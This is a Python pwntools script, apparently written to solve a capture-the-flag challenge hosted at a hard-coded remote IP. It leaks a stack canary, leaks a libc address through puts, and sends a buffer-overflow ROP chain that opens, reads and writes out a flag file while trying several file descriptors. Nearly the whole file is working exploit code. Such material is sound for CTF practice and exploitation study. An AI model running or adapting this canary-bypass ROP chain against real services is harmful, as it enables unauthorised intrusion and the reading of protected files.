#!/usr/bin/env python3
"""Test ORW with different assumed fds and paths."""
import sys, time
from pwn import *

context.log_level = "error"
HOST, PORT = "169.58.126.107", 5000
VULN = 0x401453; PUTS_PLT = 0x401040; PUTS_GOT = 0x403fc0; GADGET = 0x4012e0
FLAG_PATH = 0x404060
LIBC_PUTS = 0x82060; LIBC_OPEN = 0x106b10; LIBC_READ = 0x1072b0; LIBC_WRITE = 0x107d10
POP_RDI = 0x2a9b7; POP_RSI = 0x29e29; POP_RDX = 0x96372; RET = 0x2846b


def leak_canary(io, timeout=4):
    io.recvuntil(b"Enter your name: ", timeout=timeout)
    io.send(b"A" * 72 + b"\x41")
    io.recvuntil(b"Hello, ", timeout=timeout)
    d = io.recvline(timeout=timeout)
    if len(d) < 86:
        raise RuntimeError("short")
    return b"\x00" + d[73:80], u64(d[80:86].ljust(8, b"\x00"))


def stage1(io):
    canary, M = leak_canary(io)
    io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
    io.send(b"B" * 72 + canary + b"C" * 8 + p64(GADGET) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(VULN))
    io.recvuntil(b"Message received.\n", timeout=4)
    libc = u64(io.recv(6, timeout=4).ljust(8, b"\x00")) - LIBC_PUTS
    return canary, M, libc


def try_orw(fd, path=FLAG_PATH, buf=0x404100, wait=2.5):
    for attempt in range(4):
        io = remote(HOST, PORT, timeout=6)
        try:
            canary, M, libc = stage1(io)
            if libc % 0x1000:
                io.close(); continue
            c2, _ = leak_canary(io)
            io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
            rdi = libc + POP_RDI; rsi = libc + POP_RSI; rdx = libc + POP_RDX; ret = libc + RET
            chain = (p64(ret) + p64(rdi) + p64(path) + p64(rsi) + p64(0) + p64(libc + LIBC_OPEN)
                     + p64(rdi) + p64(fd) + p64(rsi) + p64(buf) + p64(rdx) + p64(0x100)
                     + p64(libc + LIBC_READ) + p64(rdi) + p64(1) + p64(rsi) + p64(buf)
                     + p64(rdx) + p64(0x100) + p64(libc + LIBC_WRITE))
            payload = b"D" * 72 + c2 + b"E" * 8 + chain
            if len(payload) > 0x100:
                print(f"[!] too long {len(payload)}"); io.close(); return
            io.send(payload)
            out = io.recvrepeat(wait)
            print(f"=== fd={fd} path={path:#x} out={out!r}")
            io.close(); return
        except Exception as e:
            print(f"[!] attempt {attempt}: {e}")
            try: io.close()
            except Exception: pass


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "fds":
        for fd in [3, 4, 5, 6, 7]:
            try_orw(fd)
    else:
        try_orw(int(sys.argv[1]) if len(sys.argv) > 1 else 3)
